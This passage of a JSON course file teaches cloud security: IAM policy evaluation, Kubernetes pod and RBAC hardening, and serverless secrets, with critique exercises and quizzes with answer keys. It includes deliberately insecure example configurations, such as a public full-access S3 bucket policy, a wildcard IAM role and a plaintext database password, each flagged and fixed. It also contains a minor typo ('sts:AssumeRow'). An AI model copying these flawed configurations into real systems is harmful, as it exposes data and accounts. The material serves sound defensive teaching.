            "blank": "Blank slate: write the audit checklist for cross-account IAM trust in your org: the five policy layers to check per role, the condition keys that must be present on account-level trusts, and the one CloudTrail query that finds roles whose granted permissions exceed their used permissions."
          },
          "critique": {
            "brief": "A platform team's new IAM module looks disciplined. One line quietly reintroduces the wildcard problem it was written to fix.",
            "code": "module \"iam_role\" {\n  name = \"payments-reader\"\n  policy = jsonencode({\n    Version = \"2012-10-17\"\n    Statement = [{\n      Effect = \"Allow\"\n      Action = [\"s3:Get*\", \"s3:List*\"]\n      Resource = \"*\"\n    }]\n  })\n}",
            "fix": "Actions are scoped but Resource is a wildcard; the role reads every bucket in the account, including ones holding customer PII or the terraform state file; least privilege was applied to verbs and abandoned on nouns. Correct: Resource lists the specific bucket ARNs this role serves, with the object-level ARN for read paths. The broken assumption: wildcard resources are fine when actions are narrow; GetObject on the wrong bucket is still unauthorized access."
          },
          "intro": "<p>In the cloud, <strong>IAM (Identity and Access Management)</strong> is your main security perimeter. Understanding how cloud providers evaluate policies in order (explicit deny -> guardrails/SCPs -> allow rules -> implicit deny) prevents accidental privilege escalation and public S3 bucket leaks.</p>",
          "artifact": {
            "caption": "s3 bucket policy (tfsec-flagged terraform output)",
            "type": "code",
            "body": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [{\n    \"Effect\": \"Allow\",\n    \"Principal\": \"*\",\n<span class=\"err\">    \"Action\": \"s3:*\",</span>\n    \"Resource\": [<span class=\"err\">\"arn:aws:s3:::corp-backups\",</span> \"arn:aws:s3:::corp-backups/*\"]\n  }]\n}\n<span class=\"cm\"># tfsec: public principal with full actions on a backup bucket</span>",
            "notes": "<p><span class=\"an\">Read</span>Principal * with s3:* means any principal anywhere can read and overwrite the backup bucket. Fix: pin the principal to the consuming role's ARN, narrow actions to what that role calls, and add an aws:SecureTransport condition.</p>"
          },
          "diagram": {
            "title": "IAM policy evaluation order",
            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"45\" width=\"130\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"85\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">request</text><line x1=\"150\" y1=\"67\" x2=\"215\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"220,67 210,62 210,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"220\" y=\"45\" width=\"150\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"295\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">SCP / boundary</text><line x1=\"370\" y1=\"67\" x2=\"435\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"440,67 430,62 430,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"440\" y=\"45\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"510\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">id + resource</text><line x1=\"580\" y1=\"67\" x2=\"615\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"620,67 610,62 610,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"620\" y=\"45\" width=\"80\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"660\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">deny</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>AWS IAM policy evaluation order</h4><ol><li><strong>Explicit Deny wins always</strong>: if ANY policy (identity, resource, SCP, or boundary) says <code>Deny</code>, access is blocked, period.</li><li><strong>Organization SCPs &amp; Permission Boundaries</strong>: act as a ceiling. An action must be allowed by BOTH the guardrail AND the identity/resource policy.</li><li><strong>Identity &amp; Resource Allows</strong>: if no deny exists and guardrails allow it, an explicit <code>Allow</code> grants access.</li><li><strong>Implicit Deny</strong>: anything not explicitly allowed is denied by default.</li></ol><h4>Stopping public storage leaks</h4><p>Turn on account-level <strong>S3 Block Public Access</strong> so a single misconfigured bucket policy or ACL cannot expose customer files to the internet.</p><h4>Common traps</h4><ul><li>A permission boundary sets the <em>maximum</em> allowed actions; it does not grant permissions by itself and can never override an explicit <code>Deny</code>.</li></ul></div>",
          "simple": {
            "title": "Deny wins first",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">request</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">evaluate</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">deny wins</text></svg>"
          },
          "recall": "IAM evaluation: Explicit Deny always wins -> SCPs/boundaries set the ceiling -> Identity/Resource Allow -> Implicit Deny by default.",
          "quiz": [
            {
              "q": "What is the minimal correct fix for the bucket policy in the artifact?",
              "o": [
                "Delete the Resource array to scope the policy implicitly",
                "Replace Principal * with the specific role ARN that needs access and narrow Action to the operations that role performs",
                "Add an aws:SecureTransport condition; that alone closes the hole",
                "Set the bucket to private in the console and leave the policy as-is"
              ],
              "a": 1,
              "why": "Public access comes from the wildcard principal and actions; pinning both closes it. HTTPS-only or console settings still leave an internet-wide grant.",
              "d": {
                "0": "Removing the Resource array makes the statement invalid; Resource is required; and 'scoping implicitly' does not exist: unscoped means the policy fails validation or applies nowhere.",
                "2": "The aws:SecureTransport condition enforces HTTPS in transit; it does nothing about who may connect; an internet-wide principal still receives an internet-wide grant over encrypted channels.",
                "3": "Console privacy settings do not override an explicit Allow with Principal-wildcard in the bucket policy; policy evaluation proceeds and the wildcard principal still grants; the two controls operate at different layers."
              }
            },
            {
              "q": "An IAM role in account A trusts 'all of account B' with no condition keys. What risk does that create?",
              "o": [
                "Account B users automatically receive admin in account A",
                "Any principal in B permitted to assume roles can access A's resources; without conditions like ExternalId the trust is broad",
                "Cross-account roles cannot be assumed at all without SAML",
                "The risk applies only to S3, not other services"
              ],
              "a": 1,
              "why": "Account-level trust delegates the decision to account B; condition keys such as ExternalId or sts:RoleSessionName restore control over who actually assumes.",
              "d": {
                "0": "Trust delegation does not confer roles automatically; account B's principals still need sts:AssumeRow permission and must choose the role; the risk is the breadth of who can, not automatic admin.",
                "2": "SAML is one federation mechanism among several; direct trust relationships between accounts need no SAML; the claim confuses identity federation with role assumption.",
                "3": "Account-level wildcards apply to every service supporting resource policies and role trust; S3, KMS, SQS, STS itself; S3 is just the most breach-illustrated case."
              }
            },
            {
              "q": "An EC2 instance profile has held AdministratorAccess 'temporarily' since 2023. CloudTrail shows it only calls s3:PutObject. Best remediation?",
              "o": [
                "Leave it; redeploys may need the full admin set",
                "Replace it with a policy scoped to the actions actually observed, then verify deployments still work",
                "Delete the role immediately without a replacement",
                "Rotate the instance's access keys weekly instead"
              ],
              "a": 1,
              "why": "Observed behavior defines the least-privilege policy; measured reduction with a verification step is safe, while deletion or key rotation changes nothing structural.",
              "d": {
                "0": "Redeploys needing admin is speculation against 90 days of CloudTrail evidence showing only PutObject; measure first; the data exists and it says otherwise.",
                "2": "Deleting without replacement breaks deployments on the next attach and creates an outage; remediation should reduce privilege with a verification window, not trade over-permission for downtime.",
                "3": "Key rotation changes the credential, not the grant; the role still holds AdministratorAccess, so rotating the instance's keys is ritual against this finding."
              }
            },
            {
              "q": "The artifact's Principal-wildcard policy would be caught by tfsec. But your org also has this identity policy attached to 40 roles: Action s3:*, Resource arn:aws:s3:::corp-*. Reusing the l2 IAM need-to-know lesson, which statement best names the flaw and its blast radius?",
              "o": [
                "No flaw; the resource ARN pattern shows restraint compared to a full wildcard",
                "The flaw is role-level over-breadth: every one of the 40 roles can read and write every corp-* bucket; the l2 need-to-know lesson says each role's policy must enumerate the buckets that role actually serves, or one compromised role reaches all of them",
                "The flaw is the wildcard in the version key",
                "It is only a flaw if the buckets are also public"
              ],
              "a": 1,
              "why": "Over-breadth per role multiplies across roles: 40 roles times every corp bucket is a huge blast radius where need-to-know demands per-role enumeration of actual buckets.",
              "d": {
                "0": "Resource patterns feel restrained next to Action wildcards; but corp-* matches every bucket including ones created tomorrow; restraint is measured per role against need, not against the worst policy in the account.",
                "2": "The version key is a fixed schema string (2012-10-17) present in every valid policy; it is not an access grant and cannot be a flaw.",
                "3": "Publicness is one exposure path among several; a private but corp-wide-readable bucket means any compromised role reads all customer data; internal reachability is the blast radius the lesson measures."
              }
            }
          ]
        },
        {
          "id": "containers",
          "title": "Container & Kubernetes security",
          "mins": 13,
          "puzzle": {
            "q": "Your payments pod's service account can list secrets in prod. A teammate shrugs: it is not cluster-admin, so worst case it reads some config. You ask what the secrets in that namespace contained per last quarter's audit. They check: the registry pull secret, the TLS wildcard key, and the database password for every service in the namespace. Re-run the risk math: what does get-and-list secrets on one namespace actually buy an attacker?",
            "hint": "What is stored in secrets, who else references those secrets, and can the attacker leave the namespace with them?",
            "answer": "Reading namespace secrets typically yields the wildcard TLS private key, registry credentials (possibly with push rights) and service database passwords; in one API call. The 'not cluster-admin' comfort misses that secrets are the credential store: from inside the namespace the attacker holds keys to move laterally (database), impersonate the service (TLS) or poison the supply chain (registry). Namespace-scoped RBAC is real scope; but secrets are the highest-value object class in it."
          },
          "analogy": {
            "model": "A pod's service account is a hotel keycard coded for one floor: it opens the guest rooms (pods) on that floor and the supply closet (secrets); and the supply closet turns out to hold master copies of every room's key.",
            "breaks": "A hotel floors off the supply closet and audits master keys; Kubernetes namespaces have no such separation by default; secrets live one RBAC verb away from the workloads. And the card cannot leave the building, while a service-account token is a bearer credential that works from anywhere with API access: steal the card, use it remotely."
          },
          "practice": {
            "worked": "Hardening the artifact pod step by step, reasoning per field: image payments:latest; a floating reference; pin to digest for reproducibility and supply-chain accountability. securityContext null; add runAsNonRoot, readOnlyRootFilesystem, allowPrivilegeEscalation false, drop ALL capabilities; each field answers one escape-vector class (root, writable runtime, setuid, kernel interfaces). RBAC: payments-sa holds pod CRUD and secrets get/list; trim to the verbs the controller actually uses, such as watch pods; move secrets access to a separate account if genuinely needed. Each change shrinks one specific capability.",
            "step2": "Nearly finished: the securityContext is written. One judgment remains: readOnlyRootFilesystem will break the app, which writes temp files to /tmp. What is the minimal correct accommodation, and why is it better than dropping the read-only requirement?",
            "step2sol": "Mount an emptyDir volume (or tmpfs) at /tmp; the root filesystem stays immutable while the app gets its scratch space; a writable volume on a known path is auditable, while a writable root filesystem means every library and binary on the image is a live-modification target for an attacker inside the container.",
            "step3": "Half done: hardening is applied to the pod. Finish the defense-in-depth pass: name the three cluster-level controls that protect the next pod from inheriting today's default permissiveness, each with its mechanism.",
            "step3sol": "One: admission policies (Kyverno, OPA or native ValidatingAdmissionPolicy) rejecting pods lacking a securityContext or using :latest; enforcement at creation, so defaults cannot regress. Two: default NetworkPolicies denying east-west traffic per namespace, opened per requirement. Three: RBAC aggregated roles per service account, with automountServiceAccountToken false where the app never calls the API. The pattern: pod-spec hardening fixes one pod; admission, network and RBAC defaults fix the fleet.",
            "blank": "Blank slate: write the pod security baseline for your org as a reviewable checklist: required securityContext fields, forbidden configurations, RBAC rules per workload class, and the admission-policy rule you would deploy first; with its exact rejection message text."
          },
          "critique": {
            "brief": "A platform engineer's hardening pull request claims least privilege. One hunk quietly preserves the escape prize.",
            "code": "- image: payments:latest\n+ image: payments@sha256:9f2c...\n+ securityContext:\n+   runAsNonRoot: true\n+   readOnlyRootFilesystem: true\n  serviceAccountName: payments-sa\n  # RBAC unchanged:\n  # payments-sa: [get list watch create delete] pods,\n  # [get list] secrets  (\"room for the operator\")",
            "fix": "The escape prize is the unchanged RBAC: a service account that can create pods in prod can schedule a privileged, host-mounted pod; effectively root on the node; regardless of how hardened the original pod is; and secrets read remains the credential-store problem from this lesson. Correct: trim to the verbs the operator truly uses, move secret access to a dedicated account, and document each verb against a real API call. The broken assumption: hardening the container matters more than hardening what the container's identity may do."
          },
          "intro": "<p><strong>Containers</strong> share the host Linux kernel, so a misconfigured container (like running as <code>root</code> or with <code>privileged: true</code>) can break out onto the underlying node. In <strong>Kubernetes</strong>, pod security depends on minimal pinned images, non-root security contexts, tight RBAC service accounts, and NetworkPolicies.</p>",
          "artifact": {
            "caption": "kubectl get pod -o json (security-relevant fields) + auth can-i",
            "type": "terminal",
            "body": "$ kubectl get pod payments-7d9f8 -o json | jq '.spec.containers[0] | {image, securityContext}'\n{\n  \"image\": \"payments:latest\",\n  \"securityContext\": null\n}\n$ kubectl auth can-i --list --as=system:serviceaccount:prod:payments-sa\nResources      Verbs\n<span class=\"err\">pods           [get list watch create delete]</span>\n<span class=\"err\">secrets        [get list]</span>\n<span class=\"cm\"># default service account with pod+secret CRUD in prod: the escape prize</span>",
            "notes": "<p><span class=\"an\">Read</span>Two findings in ten lines: an unpinned image with no securityContext (root, writable fs, full caps) and a service account that can read every secret in prod. Fix: digest-pinned minimal image, runAsNonRoot, readOnlyRootFilesystem, and a role trimmed to the verbs the app actually calls.</p>"
          },
          "explain": "<div class=\"explain\"><h4>Four layers of container &amp; Kubernetes hardening</h4><ul><li><strong>Image hygiene</strong>: use minimal base images (like distroless or Alpine), scan for CVEs, and pin images by immutable SHA-256 digest rather than mutable <code>:latest</code> tags.</li><li><strong>Pod <code>securityContext</code></strong>: set <code>runAsNonRoot: true</code>, <code>readOnlyRootFilesystem: true</code>, <code>allowPrivilegeEscalation: false</code>, and drop all Linux capabilities. Never use <code>privileged: true</code> unless strictly required.</li><li><strong>Kubernetes RBAC</strong>: avoid giving pods broad permissions like <code>list secrets</code> across a namespace; a compromised app can steal every secret in that namespace, even with read-only access!</li><li><strong>NetworkPolicy</strong>: by default in Kubernetes, every pod can talk to every other pod. Add NetworkPolicies to allow only required service-to-service flows.</li></ul></div>",
          "simple": {
            "title": "Shrink the blast",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">minimal image</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">non-root</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">scoped RBAC</text></svg>"
          },
          "recall": "Containers share the host kernel. Pin minimal images, run non-root with read-only rootfs, restrict pod RBAC (no broad secret listing), and enforce NetworkPolicies.",
          "quiz": [
            {
              "q": "For the payments-7d9f8 pod in the artifact, which change most reduces the blast radius of a compromise?",
              "o": [
                "Renaming the service account for clarity",
                "Adding a securityContext (runAsNonRoot, readOnlyRootFilesystem, dropped capabilities) and trimming the service account to needed verbs",
                "Increasing the replica count for redundancy",
                "Moving the pod to a different namespace with identical RBAC"
              ],
              "a": 1,
              "why": "Non-root execution and read-only filesystem limit in-container impact, and scoped RBAC caps what a stolen token achieves; naming and capacity change neither.",
              "d": {
                "0": "Renaming clarifies nothing about permissions; the token's power lives in the RBAC bindings, which survive any rename; cosmetic hygiene mistaken for scope reduction.",
                "2": "Replica count addresses availability, not blast radius; five hardened pods are safer than one, but five over-privileged pods are five theft targets; the question asked about compromise impact.",
                "3": "A different namespace with identical RBAC reshuffles names; the verbs and secrets reach follow the account, which is unchanged; least privilege is about granted verbs, not folder labels."
              }
            },
            {
              "q": "A pod mounts the default service account token and runs a third-party image. Why does that combination worry a reviewer?",
              "o": [
                "Third-party images cannot read mounted tokens",
                "The token plus a flawed image lets a compromised container act with the service account's cluster permissions",
                "Tokens expire too quickly for long-running pods",
                "Default tokens grant cluster-admin in every cluster"
              ],
              "a": 1,
              "why": "The token is a credential already inside the container; image quality determines who wields it, and default RBAC breadth decides the damage.",
              "d": {
                "0": "Images read mounted tokens freely; the token is just a file at a known path inside the container; image provenance is exactly why you care who wrote it.",
                "2": "Default tokens are long-lived projected credentials that renew themselves; the expiry concern is backwards; the concern is what they authorize, which the correct option states.",
                "3": "Default tokens grant only what RBAC binds; often meaningful but rarely cluster-admin; overstating the default is how real over-binding gets missed."
              }
            },
            {
              "q": "CI builds a 1.2 GB image from ubuntu:22.04 with a full JDK, running as root. What is the concrete security cost?",
              "o": [
                "Large images slow the registry; nothing more",
                "More packages mean a larger exploitable surface, and root-in-container raises escape impact; a slim non-root image shrinks both",
                "Kubernetes refuses to schedule images over 1 GB",
                "The JDK license terms expire in production"
              ],
              "a": 1,
              "why": "Image size correlates directly with CVE surface and patching burden; user selection determines post-escape privileges inside the container.",
              "d": {
                "0": "Registry speed is an ops cost, not the security cost; the question asks for the concrete security consequence: attack surface plus privilege, both of which scale with image content.",
                "2": "Kubernetes happily schedules multi-GB images; quota and disk are the limits, not security; the claim confuses resource management with attack surface.",
                "3": "JDK licensing is a legal question with no security bearing here; the security cost is the hundreds of packages and root privilege, not the license text."
              }
            },
            {
              "q": "A pod escapes to the node via a privileged container. Reusing the l1 Linux lesson, which observation explains why container isolation is not a security boundary the way a VM's is?",
              "o": [
                "Containers run a different kernel than the host; the incompatibility causes escapes",
                "Containers share the host kernel; namespaces and cgroups partition views and resources (the l1 Linux isolation lesson), but every container makes syscalls into the same kernel; a kernel vulnerability or privileged mount is shared state, while a VM's hypervisor separates kernels entirely",
                "Containers cannot run as root; escapes only happen through misconfiguration",
                "Docker images are unsigned by default; signing would prevent escapes"
              ],
              "a": 1,
              "why": "Namespaces partition what processes see; they do not partition the kernel itself; shared kernel means shared fate, which is the precise engineering reason a VM boundary is stronger than a container boundary.",
              "d": {
                "0": "Containers run the host's kernel by definition; a 'different kernel' would be a VM; the incompatibility story confuses image libc versions with the kernel boundary question.",
                "2": "Containers absolutely run as root by default; that is why runAsNonRoot exists in this very lesson; the claim inverts the pod security standard's premise.",
                "3": "Image signing is supply-chain integrity; it addresses who built the image, not what a running container can reach on the shared kernel; orthogonal controls, and the escape lives in the kernel boundary."
              }
            }
          ]
        },
        {
          "id": "serverless",
          "title": "Serverless & cloud-native appsec",
          "mins": 12,
          "puzzle": {
            "q": "Your serverless config encrypts environment variables at rest with a KMS key. An attacker who compromised a deployment-pipeline role reads the function's configuration via the API; and gets the database password anyway. Your teammate protests: but the variables are encrypted! Both are right about their own layer. Explain the two layers, and where the design actually failed.",
            "hint": "Encryption at rest protects the stored copy. Who can ask the API to hand back the decrypted value?",
            "answer": "Two layers: at-rest encryption protects the stored configuration against storage-level access (disk theft, snapshot leaks); the IAM permission to read function configuration returns values decrypted in-flight to any principal holding it. The failure is not the encryption; it is that a deployment-pipeline role legitimately needs broad configuration access, so the secret rides along inside it. Structural fix: move the secret to a secrets manager with per-function access grants, so the pipeline never needs to see plaintext at all."
          },
          "analogy": {
            "model": "Environment variables are a note taped inside the function's lunchbox: the KMS lock protects the lunchbox in the locker (at rest), but anyone the lunchbox is handed to; the deploy pipeline, the console, anyone with describe permissions; opens it and reads the note.",
            "breaks": "A lunchbox has one owner; a serverless function has many legitimate readers (pipeline, operators, monitoring) each granted by IAM, so 'who can read the note' is a policy answer that changes with every role grant. And the note is plaintext the moment the function runs; at-rest encryption says nothing about the runtime, the logs or error traces."
          },
          "practice": {
            "worked": "Scoping the artifact config, narrating each move: provider-level iamRoleStatements with Action-wildcard and Resource-wildcard applies to every function; the blast radius of any single compromise is the whole account. Step one: move role statements per function; createOrder needs orders-table write and nothing else. Step two: DB_PASSWORD moves to a secrets manager; the function gets a scoped get-secret-value on its own secret ARN. Step three: the pipeline role loses function-configuration read on prod functions, or the secret must live where the pipeline cannot read it. Each change removes one specific read path.",
            "step2": "Nearly finished: the secret is in the secrets manager. One judgment remains: the function now fetches the secret at every cold start. Name the operational risk this introduces, and the standard mitigation that keeps rotation safe.",
            "step2sol": "Cold-start latency plus a new failure mode (a secrets API outage breaks the function); mitigation: cache the secret in the execution environment with a TTL matching the rotation period, and rotate on a schedule with a grace window where old and new values both work; rotation without dual validity breaks in-flight functions.",
            "step3": "Half done: the createOrder function is clean. Finish the pattern for the whole service: write the per-function review checklist that catches the artifact's two failure classes (over-scoped role, plaintext secret) plus the injection class this module flags.",
            "step3sol": "Per function: one; list its IAM statements; each must map to an observed API call of that handler alone. Two; search configuration for values that look like credentials; anything found moves to the secrets manager. Three; trace every event source (S3, API gateway, queues) to the code path; any shell invocation or unsanitized string reaching an interpreter is the injection finding. Three checks, each mechanically reviewable in a pull request.",
            "blank": "Blank slate: design the secret-management standard for a 40-function serverless estate: storage location, access model, rotation policy, what may never appear in environment variables, and how you would prove compliance from audit logs in one query."
          },
          "critique": {
            "brief": "A developer's fix for the artifact's plaintext password. It passes review; and quietly keeps the secret exactly where it was.",
            "code": "functions:\n  createOrder:\n    environment:\n      DB_PASSWORD: resolved-at-deploy from SSM /prod/db/password (SecureString, KMS)\n    # SSM SecureString, KMS-encrypted.\n    # Fixed: secret no longer in plaintext.",
            "fix": "The artifact's other finding was the wildcard IAM role; and a SecureString parameter reference still resolves at deployment (or via the function's own get-parameter permission) into an environment variable the function and every configuration reader can see; the secret changed storage engines, not exposure. Correct: fetch at runtime with a per-function scoped parameter or secret policy, and fix the role scope; otherwise the pipeline and any configuration-read principal still holds the production password. The broken assumption: encryption at rest equals access control."
          },
          "intro": "<p><strong>Serverless</strong> functions (like AWS Lambda or Cloud Functions) remove OS patching, not application security. Every incoming event (S3 upload, webhook, API call) is untrusted input, and the function's <strong>IAM execution role</strong> defines the exact blast radius if an attacker exploits your code.</p>",
          "artifact": {
            "caption": "serverless.yml excerpt: over-scoped role + plaintext secret",
            "type": "code",
            "body": "provider:\n  iamRoleStatements:\n<span class=\"err\">    - Effect: Allow   Action: \"*\"   Resource: \"*\"</span>\nfunctions:\n  createOrder:\n    handler: orders.create\n    environment:\n<span class=\"err\">      DB_PASSWORD: \"Pr0d-DB-Pass-2026\"</span>\n<span class=\"cm\"># wildcard IAM role + production credential in plaintext config</span>",
            "notes": "<p><span class=\"an\">Read</span>Two findings in ten lines: a wildcard execution role and a literal production secret in the deployment file. Fix: per-function scoped statements and a secrets-manager reference instead of an inline value.</p>"
          },
          "explain": "<div class=\"explain\"><h4>The serverless threat model</h4><ul><li><strong>Event injection</strong>: attackers do not need an HTTP form to inject payloads; a malicious filename uploaded to S3 or a crafted message in an SQS queue can trigger command or SQL injection inside your function.</li><li><strong>Over-privileged execution roles</strong>: giving every Lambda function one shared 'admin' IAM role means a bug in a tiny thumbnail generator compromises your entire cloud account. Give each function its own minimal role.</li><li><strong>Secrets &amp; environment variables</strong>: encrypting environment variables at rest with KMS protects them on disk, NOT from code running inside the function (the runtime decrypts them into <code>os.environ</code> automatically).</li></ul><h4>Common traps</h4><ul><li>Remember that warm serverless containers reuse <code>/tmp</code> across invocations; never leave sensitive user data lying in <code>/tmp</code>.</li></ul></div>",
          "simple": {
            "title": "Event to role",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">event input</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">function</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">role scope</text></svg>"
          },
          "recall": "In serverless, treat every event source as untrusted input, give each function a minimal IAM role, and remember KMS-encrypted env vars are still plaintext inside the runtime.",
          "quiz": [
            {
              "q": "An attacker obtains the createOrder function's environment from the artifact's config. What do they get?",
              "o": [
                "Only the ability to invoke the function publicly",
                "A production database password plus a wildcard IAM role; direct DB access and broad AWS actions under the function's identity",
                "Read access to the source code repository",
                "Nothing; environment variables are encrypted at rest and unreadable"
              ],
              "a": 1,
              "why": "Environment reads yield the DB credential, and the wildcard role amplifies whatever the function identity can do; encryption at rest does not apply once the code runs.",
              "d": {
                "0": "Public invocation is a separate exposure; the question asks what the environment read yields, which is the credential plus the role; an attacker holding both needs no public URL at all.",
                "2": "Source repository access is a different credential question; the environment read yields runtime secrets, not git history; conflating them misses that the database password is the immediate prize.",
                "3": "At-rest encryption is real but applies to stored configuration; the API returns decrypted values to authorized principals at runtime, which is the exact path the question describes."
              }
            },
            {
              "q": "A Lambda function parses S3 event records and passes object keys into a shell command. What flaw class is this?",
              "o": [
                "IAM over-privilege on the execution role",
                "Command injection through untrusted event data; serverless inputs are still attacker-influenced",
                "Man-in-the-middle exposure on the S3 API",
                "Denial of service via function timeout"
              ],
              "a": 1,
              "why": "Event records can carry attacker-shaped keys; shelling out with them unescaped is the same injection bug as any web form, just delivered via S3.",
              "d": {
                "0": "The role scope matters for what happens after compromise; but the question names the flaw class of passing event data into a shell, which is injection regardless of what the role allows afterward.",
                "2": "S3 API transport is TLS-protected already; man-in-the-middle is not the flaw; the untrusted key travels into a shell command inside the function's own runtime.",
                "3": "Timeout tuning affects availability under load; it neither prevents nor mitigates a command injection that executes at function speed; wrong control class entirely."
              }
            },
            {
              "q": "Why can over-permissive execution roles hurt serverless more than equivalent VM IAM policies?",
              "o": [
                "Serverless roles cannot be scoped at all",
                "Functions are invoked automatically by untrusted events, so a compromised function exercises its role at machine speed with no login required",
                "Serverless logging is disabled by default",
                "IAM roles do not apply to Lambda functions"
              ],
              "a": 1,
              "why": "Event-driven invocation means no credential theft or login step is needed; compromise of one handler immediately weaponizes its role.",
              "d": {
                "0": "Serverless roles scope exactly like any IAM role; the claim confuses platform limits with practice; the artifact itself shows per-function role syntax in the same file.",
                "2": "Serverless logging is on by default; and even at full verbosity, logging does not constrain what a compromised function does with its role at invocation speed.",
                "3": "IAM roles attach to Lambda as execution roles; they are the primary security control; the claim would make this lesson's artifact meaningless."
              }
            },
            {
              "q": "The team proposes hashing the DB password into the environment instead of storing it ('like we learned in l1; never store plaintext passwords'). Apply the l1 crypto lesson precisely: why is that proposal a category error for this use case?",
              "o": [
                "Hashing is weaker than encryption, so the idea fails on strength",
                "A hash is one-way by design; the function must recover the plaintext to authenticate to the database, and l1's lesson is that hashing verifies secrets while encryption or vaulted retrieval stores recoverable ones; hashing would destroy the value the function needs",
                "Hashes are too short for database passwords",
                "Databases reject hashed passwords on the wire"
              ],
              "a": 1,
              "why": "Hashing serves verification where the secret need not be recovered; the function is a client that must present the plaintext, so a one-way digest cannot substitute for retrieval.",
              "d": {
                "0": "Strength is not the axis; a strong password hash is unbreakable and useless here for the same reason: one-way means the function cannot log in with it; the category (verification versus retrieval), not the algorithm, is the error.",
                "2": "Password length limits are a storage parameter, not a hashing property; modern password hashes accommodate any length; the objection misses the one-way principle.",
                "3": "Some databases do accept pre-hashed credentials; but that changes the authentication scheme, not the principle: the function must hold or retrieve whatever the database expects, and a hash of a password is not the password."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "tfsec flags an aws_s3_bucket_policy with Principal * and Action s3:* on a backup bucket. What is the real risk?",
          "o": [
            "Backups are encrypted at rest, so exposure is moot",
            "Any principal can read and overwrite backups; confidentiality and restore integrity are both gone",
            "It only affects bucket listing, not object contents",
            "The risk applies only to buckets with versioning disabled"
          ],
          "a": 1,
          "why": "s3:* includes overwrite and delete, so an attacker can read backups and plant trojanized ones for the next restore.",
          "d": {
            "0": "Encryption at rest protects stored objects; it does nothing about who may read, overwrite or delete them; a public principal with full actions defeats confidentiality and integrity regardless of encryption.",
            "2": "s3:* includes object reads, writes and deletes; the 'listing only' reading invents a restriction the policy does not contain.",
            "3": "Versioning helps recovery, not exposure; with a wildcard principal, an attacker reads current data and can poison future versions; the risk exists with versioning fully enabled."
          }
        },
        {
          "q": "EKS patches the control plane; worker nodes run a 2-year-old AMI. Whose job is node patching?",
          "o": [
            "The provider's; EKS is a fully managed service",
            "The customer's; worker node OS and image upgrades stay on the customer side of managed Kubernetes",
            "Nobody's until a CVE is published for the node OS",
            "The AMI publisher's, automatically"
          ],
          "a": 1,
          "why": "Managed control plane does not extend to nodes; customers own node lifecycle and every workload running on them.",
          "d": {
            "0": "EKS is managed for the control plane only; calling the whole service fully managed is precisely the shared-model error the question tests; nodes are customer EC2 instances.",
            "2": "Patch urgency does not wait for a CVE headline; unpatched nodes carry known vulnerabilities and configuration drift regardless of whether a specific CVE is published for the node OS.",
